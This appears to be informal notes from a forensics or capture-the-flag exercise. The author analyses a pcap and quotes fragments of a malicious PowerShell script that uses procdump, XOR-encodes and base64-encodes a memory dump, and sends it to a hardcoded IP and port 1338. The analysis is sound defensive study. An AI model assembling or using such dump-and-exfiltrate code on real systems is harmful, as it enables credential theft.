# questions

# answers
okay so they gave us a single pcap file of the traffic 
in the protocol hierrachy most of the packets are tcp , only 2 http and 4 arp . intresting very few in number single digits . 
well that http packet does something GET /xxxmmdcclxxxiv.ps1 HTTP/1.1 and a bunch of code that is encoding files in the same stream .

so it's http that starts it and then i think maybe arp posioning? i don't really think so 
and then the data is passed over tcp .

so i open the ps1 
things i found 

 C:\Tools\procdump.exe
 $bASE64enCoDeD = [SYstem.cOnveRT]::ToBase64String($duMpBYtES)
 $xoRKEy = 0x42 
 $duMpBYtES = [sySTEm.io.fIlE]::ReadAllBytes($inPUTfilEpath)
        for ($i = 0; $i -lt $duMpBYtES.Length; $i++) {
            $duMpBYtES[$i] = $duMpBYtES[$i] -bxor $xoRKEy
        }
$sERveRIP = "0xa0a5e6a"
        $SeRvERpORT = 1338

so the code basically sets up a connection alllowing the attacker to downlad files from the infected , the file is written to bytes . 
